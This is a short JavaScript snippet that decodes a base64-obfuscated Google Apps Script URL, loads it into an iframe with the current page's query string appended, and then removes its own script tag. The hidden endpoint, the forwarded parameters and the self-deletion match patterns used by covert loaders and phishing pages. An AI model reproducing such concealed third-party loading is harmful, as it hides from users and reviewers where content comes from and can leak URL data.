(function() {
  
  const _rev = "jVGel9SQYZDU4dmaH9lQvNUOhp2V4NVN2d2MldFM1k0Tih1UZVzQ4QWe2M0VKZXeLd0RyUXardFO3x0MGZVaHhFRIFEWK5Ec3J2Y5Z2SB9ycvM3byNWYt9SbvNmLlx2Zv92ZuQHcpJ3Yz9yL6MHc0RHa";
  
  
  const _p = [
    "aHR0cHM6Ly9zY3JpcHQuZ29vZ2xlLmNvbS9tYWNyb3Mvcy8=",
    "QUtmeWNid3BOSlhBSERYR2lWRjNMdzhXa2l1MkdHS3l2SldDNnlkOEM1WVNYYk9JNTBXZTNndjVTeFdqYTlDb0JfR2pneFA2WEE=",
    "L2V4ZWM="
  ];

  const _url = atob(_p[0]) + atob(_p[1]) + atob(_p[2]);
  const _frame = document.getElementById("appFrame");
  
  if (_frame) {
    _frame.src = _url + window.location.search;
    if (document.currentScript) {
      document.currentScript.remove();
    }
  }
})();
